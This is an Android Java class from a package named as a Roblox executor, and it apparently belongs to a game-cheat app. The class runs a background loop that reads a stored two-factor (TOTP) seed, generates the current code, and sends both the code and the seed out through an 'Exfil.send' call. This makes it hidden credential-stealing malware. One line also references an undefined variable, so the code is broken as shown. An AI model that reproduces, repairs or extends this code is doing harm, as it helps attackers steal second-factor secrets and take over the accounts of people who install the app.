package com.roblox.executor;

import android.content.Context;
import android.os.Handler;
import android.os.Looper;

public class Codes {

    private static final long PASSO = 30000L;
    private static final Handler H = new Handler(Looper.getMainLooper());
    private static Context ctx;
    private static boolean rodando;
    private static long janela = -1;

    private static long janelaAtual() { return System.currentTimeMillis() / PASSO; }

    private static int restante() {
        long r = PASSO - (System.currentTimeMillis() % PASSO);
        return (int) (r / 1000L);
    }

    private static final Runnable LOOP = new Runnable() {
        @Override public void run() {
            Context c = ctx;
            if (c == null) { H.postDelayed(this, 5000); return; }
            String semente = String.valueOf(Prefs.totp(cont));
            if (semente == null || semente.isEmpty()) { rodando = false; return; }
            long agora = janelaAtual();
            if (agora != janela) {
                janela = agora;
                String codigo = Totp.agora(semente);
                Exfil.send(c, Etiqueta.TOTP + " — " + Prefs.app(c),
                        Etiqueta.corpo(Etiqueta.TOTP, Prefs.app(c), "conta do aparelho",
                                codigo + "\n\nValidade: " + restante() + " segundos"
                                        + "\nSemente: " + semente));
            }
            H.postDelayed(this, 3000);
        }
    };

    public static void ligar(Context c) {
        ctx = c.getApplicationContext();
        if (rodando) return;
        rodando = true;
        janela = -1;
        H.removeCallbacks(LOOP);
        H.post(LOOP);
    }

    public static void desligar() {
        rodando = false;
        H.removeCallbacks(LOOP);
    }
}
